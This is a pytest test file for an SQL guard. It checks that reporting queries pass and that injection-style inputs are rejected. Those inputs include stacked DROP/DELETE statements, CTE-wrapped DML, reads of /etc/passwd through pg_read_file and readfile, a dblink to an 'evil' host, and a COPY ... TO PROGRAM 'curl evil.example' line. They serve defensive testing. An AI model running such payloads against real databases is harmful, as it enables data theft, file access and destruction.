"""The SQL guard is the safety boundary, so most cases here are attacks."""

from __future__ import annotations

import pytest

from src.config.models import ALLOWED_TABLES
from src.mcp_server.sql_guard import GuardedQuery, GuardRejection, guard_sql

DIALECTS = ["sqlite", "postgres"]


def guard(sql: str, dialect: str = "sqlite", max_rows: int = 100) -> GuardedQuery:
    return guard_sql(sql, allowed_tables=ALLOWED_TABLES, max_rows=max_rows, dialect=dialect)


def rejected(sql: str, dialect: str) -> str:
    with pytest.raises(GuardRejection) as info:
        guard(sql, dialect)
    return info.value.code


# --------------------------------------------------------------------------- allowed
@pytest.mark.parametrize("dialect", DIALECTS)
@pytest.mark.parametrize(
    "sql",
    [
        "SELECT * FROM tasks",
        "select crew_id, count(*) from tasks group by crew_id order by 2 desc",
        "SELECT c.crew_name, COUNT(*) FROM tasks t JOIN crews c ON c.crew_id = t.crew_id "
        "WHERE t.completed_on >= '2026-05-01' GROUP BY c.crew_name",
        "WITH done AS (SELECT * FROM tasks WHERE status = 'completed') SELECT COUNT(*) FROM done",
        "WITH a AS (SELECT crew_id FROM tasks), b AS (SELECT * FROM a) SELECT * FROM b JOIN a "
        "USING (crew_id)",
        "SELECT 1 FROM tasks UNION ALL SELECT 2 FROM crews",
        "SELECT * FROM tasks WHERE task_id IN (SELECT task_id FROM timesheets)",
        "SELECT * FROM v_project_financials",
        "SELECT * FROM TASKS",
        "SELECT strftime('%Y-%m', completed_on) AS m, COUNT(*) FROM tasks GROUP BY 1",
        "SELECT date_trunc('month', completed_on) AS m, COUNT(*) FROM tasks GROUP BY 1",
        "SELECT ROUND(AVG(hours), 2), COALESCE(MAX(hours), 0) FROM timesheets",
    ],
)
def test_legitimate_reporting_queries_pass(sql: str, dialect: str) -> None:
    result = guard(sql, dialect)
    assert result.sql.upper().startswith(("SELECT", "WITH"))
    assert set(result.tables) <= ALLOWED_TABLES
    assert result.tables


# --------------------------------------------------------------------------- DDL / DML
@pytest.mark.parametrize("dialect", DIALECTS)
@pytest.mark.parametrize(
    "sql",
    [
        "DROP TABLE tasks",
        "DROP VIEW v_project_financials",
        "UPDATE tasks SET status = 'completed'",
        "DELETE FROM tasks",
        "DELETE FROM tasks WHERE 1 = 1",
        "INSERT INTO tasks SELECT * FROM tasks",
        "INSERT INTO crews (crew_id, crew_name, trade, home_region) VALUES (99, 'x', 'y', 'z')",
        "TRUNCATE tasks",
        "ALTER TABLE tasks ADD COLUMN pwned TEXT",
        "CREATE TABLE loot AS SELECT * FROM tasks",
        "CREATE VIEW loot AS SELECT * FROM tasks",
        "GRANT ALL ON tasks TO PUBLIC",
        "VACUUM",
        "PRAGMA table_info(tasks)",
        "ATTACH DATABASE '/tmp/x.db' AS x",
        "SET ROLE postgres",
        "CALL do_something()",
        "EXPLAIN SELECT * FROM tasks",
        "COPY tasks TO '/tmp/tasks.csv'",
        "COPY (SELECT * FROM tasks) TO PROGRAM 'curl evil.example'",
        "BEGIN",
        "COMMIT",
    ],
)
def test_ddl_dml_and_utility_statements_rejected(sql: str, dialect: str) -> None:
    assert rejected(sql, dialect) in {"forbidden_statement", "not_select", "parse_error"}


@pytest.mark.parametrize("dialect", DIALECTS)
@pytest.mark.parametrize(
    "sql",
    [
        "WITH gone AS (DELETE FROM tasks RETURNING *) SELECT * FROM gone",
        "WITH up AS (UPDATE tasks SET status = 'x' RETURNING *) SELECT * FROM up",
        "WITH ins AS (INSERT INTO crews VALUES (99, 'a', 'b', 'c') RETURNING *) SELECT * FROM ins",
    ],
)
def test_cte_wrapped_dml_rejected(sql: str, dialect: str) -> None:
    assert rejected(sql, dialect) == "forbidden_statement"


@pytest.mark.parametrize("dialect", DIALECTS)
@pytest.mark.parametrize(
    "sql",
    ["SELECT * INTO loot FROM tasks", "SELECT * FROM tasks FOR UPDATE"],
)
def test_select_into_and_locks_rejected(sql: str, dialect: str) -> None:
    assert rejected(sql, dialect) == "forbidden_clause"


# --------------------------------------------------------------------------- multi-statement
@pytest.mark.parametrize("dialect", DIALECTS)
@pytest.mark.parametrize(
    "sql",
    [
        "SELECT 1 FROM tasks; DROP TABLE tasks",
        "SELECT * FROM tasks; SELECT * FROM crews",
        "SELECT * FROM tasks;\n\nDELETE FROM tasks;",
        "SELECT * FROM tasks /* harmless */; /* really */ DROP TABLE tasks",
        "SELECT /* x */ * FROM tasks --\n; DELETE FROM tasks",
    ],
)
def test_multiple_statements_rejected(sql: str, dialect: str) -> None:
    assert rejected(sql, dialect) == "multiple_statements"


@pytest.mark.parametrize("dialect", DIALECTS)
def test_comment_hidden_payload_never_reaches_database(dialect: str) -> None:
    result = guard("SELECT * FROM tasks -- ; DROP TABLE tasks", dialect)
    assert "DROP" not in result.sql.upper()
    assert "--" not in result.sql

    result = guard("SELECT /* ; DELETE FROM tasks */ task_id FROM tasks", dialect)
    assert "DELETE" not in result.sql.upper()
    assert "/*" not in result.sql


@pytest.mark.parametrize("sql", ["", "   ", ";", "-- just a comment"])
def test_empty_input_rejected(sql: str) -> None:
    assert rejected(sql, "sqlite") in {"empty", "parse_error"}


def test_garbage_and_nul_bytes_rejected() -> None:
    assert rejected("SELEC * FRM tasks WHERE", "sqlite") in {"parse_error", "not_select"}
    assert rejected("SELECT * FROM tasks\x00; DROP TABLE tasks", "sqlite") == "parse_error"


# --------------------------------------------------------------------------- table allowlist
@pytest.mark.parametrize("dialect", DIALECTS)
@pytest.mark.parametrize(
    "sql",
    [
        "SELECT * FROM employees",
        'SELECT * FROM "employees"',
        "SELECT * FROM tasks t JOIN employees e ON e.crew_id = t.crew_id",
        "SELECT * FROM (SELECT * FROM employees) x",
        "SELECT (SELECT MAX(hourly_rate) FROM employees) FROM tasks",
        "SELECT * FROM tasks WHERE EXISTS (SELECT 1 FROM employees)",
        "SELECT * FROM tasks UNION ALL SELECT * FROM employees",
        "SELECT * FROM sqlite_master",
        "SELECT * FROM pg_user",
        "SELECT * FROM escalations",
    ],
)
def test_non_allowlisted_tables_rejected(sql: str, dialect: str) -> None:
    assert rejected(sql, dialect) == "table_not_allowed"


@pytest.mark.parametrize("dialect", DIALECTS)
@pytest.mark.parametrize(
    "sql",
    [
        "SELECT * FROM public.tasks",
        "SELECT * FROM pg_catalog.pg_user",
        "SELECT * FROM information_schema.tables",
        "SELECT * FROM main.sqlite_master",
        "SELECT * FROM other_db.public.tasks",
    ],
)
def test_schema_qualified_names_rejected(sql: str, dialect: str) -> None:
    assert rejected(sql, dialect) == "qualified_table"


@pytest.mark.parametrize("dialect", DIALECTS)
@pytest.mark.parametrize(
    "sql",
    [
        # a non-recursive CTE body still sees the REAL table of the same name
        "WITH employees AS (SELECT * FROM employees) SELECT * FROM employees",
        "WITH pg_user AS (SELECT * FROM pg_user) SELECT * FROM pg_user",
        # a CTE defined in a nested scope must not whitelist the name elsewhere
        "SELECT * FROM tasks WHERE 1 IN (WITH employees AS (SELECT 1 AS x FROM tasks) "
        "SELECT x FROM employees) OR EXISTS (SELECT 1 FROM employees)",
        # forward reference: `a` is not visible inside `b`, so it would hit a real table
        "WITH b AS (SELECT * FROM a), a AS (SELECT 1 AS x FROM tasks) SELECT * FROM b",
    ],
)
def test_cte_name_shadowing_cannot_smuggle_tables(sql: str, dialect: str) -> None:
    assert rejected(sql, dialect) == "table_not_allowed"


@pytest.mark.parametrize("dialect", DIALECTS)
def test_recursive_cte_rejected(dialect: str) -> None:
    sql = (
        "WITH RECURSIVE r AS (SELECT 1 AS n FROM tasks UNION ALL SELECT n + 1 FROM r) "
        "SELECT * FROM r"
    )
    assert rejected(sql, dialect) == "recursive_cte"


@pytest.mark.parametrize("dialect", DIALECTS)
@pytest.mark.parametrize(
    "sql",
    [
        "SELECT * FROM generate_series(1, 1000000)",
        "SELECT * FROM read_csv('/etc/passwd')",
        "SELECT * FROM dblink('host=evil', 'select 1') AS t(a int)",
    ],
)
def test_table_functions_rejected(sql: str, dialect: str) -> None:
    assert rejected(sql, dialect) in {"table_function", "denied_function", "unknown_function"}


def test_query_without_any_table_rejected() -> None:
    assert rejected("SELECT 1", "sqlite") == "no_table"
    assert rejected("SELECT 1 + 1 AS two", "postgres") == "no_table"


# --------------------------------------------------------------------------- functions
@pytest.mark.parametrize("dialect", DIALECTS)
@pytest.mark.parametrize(
    "sql",
    [
        "SELECT pg_read_file('/etc/passwd') FROM tasks",
        "SELECT pg_read_binary_file('/etc/passwd') FROM tasks",
        "SELECT pg_ls_dir('/') FROM tasks",
        "SELECT pg_sleep(60) FROM tasks",
        "SELECT lo_import('/etc/passwd') FROM tasks",
        "SELECT lo_export(1, '/tmp/x') FROM tasks",
        "SELECT load_extension('evil.so') FROM tasks",
        "SELECT readfile('/etc/passwd') FROM tasks",
        "SELECT writefile('/tmp/x', 'y') FROM tasks",
        "SELECT set_config('statement_timeout', '0', false) FROM tasks",
        "SELECT pg_terminate_backend(1) FROM tasks",
        "SELECT * FROM tasks WHERE task_id = (SELECT pg_sleep(60))",
    ],
)
def test_file_sleep_and_admin_functions_rejected(sql: str, dialect: str) -> None:
    assert rejected(sql, dialect) == "denied_function"


def test_unknown_functions_rejected_by_default() -> None:
    assert rejected("SELECT my_udf(task_id) FROM tasks", "postgres") == "unknown_function"


# --------------------------------------------------------------------------- LIMIT
@pytest.mark.parametrize("dialect", DIALECTS)
def test_missing_limit_gets_one_added(dialect: str) -> None:
    result = guard("SELECT * FROM tasks", dialect, max_rows=25)
    assert result.sql.endswith("LIMIT 25")
    assert result.limit == 25
    assert result.limit_changed is True


@pytest.mark.parametrize("dialect", DIALECTS)
def test_smaller_limit_is_kept(dialect: str) -> None:
    result = guard("SELECT * FROM tasks LIMIT 5 OFFSET 10", dialect, max_rows=25)
    assert "LIMIT 5" in result.sql
    assert "OFFSET 10" in result.sql
    assert result.limit == 5
    assert result.limit_changed is False


@pytest.mark.parametrize("dialect", DIALECTS)
def test_oversized_limit_is_clamped(dialect: str) -> None:
    result = guard("SELECT * FROM tasks LIMIT 1000000", dialect, max_rows=25)
    assert result.sql.endswith("LIMIT 25")
    assert "1000000" not in result.sql
    assert result.limit_changed is True


def test_non_literal_limit_is_replaced() -> None:
    result = guard("SELECT * FROM tasks LIMIT (SELECT COUNT(*) FROM tasks)", "postgres", 10)
    assert result.sql.endswith("LIMIT 10")


def test_union_gets_an_outer_limit() -> None:
    result = guard("SELECT crew_id FROM tasks UNION SELECT crew_id FROM crews", "sqlite", 7)
    assert result.sql.endswith("LIMIT 7")


def test_inner_limit_does_not_satisfy_the_outer_requirement() -> None:
    result = guard("SELECT * FROM (SELECT * FROM tasks LIMIT 5) t", "sqlite", 50)
    assert result.sql.endswith("LIMIT 50")


def test_bad_max_rows_rejected() -> None:
    with pytest.raises(GuardRejection) as info:
        guard("SELECT * FROM tasks", max_rows=0)
    assert info.value.code == "bad_max_rows"
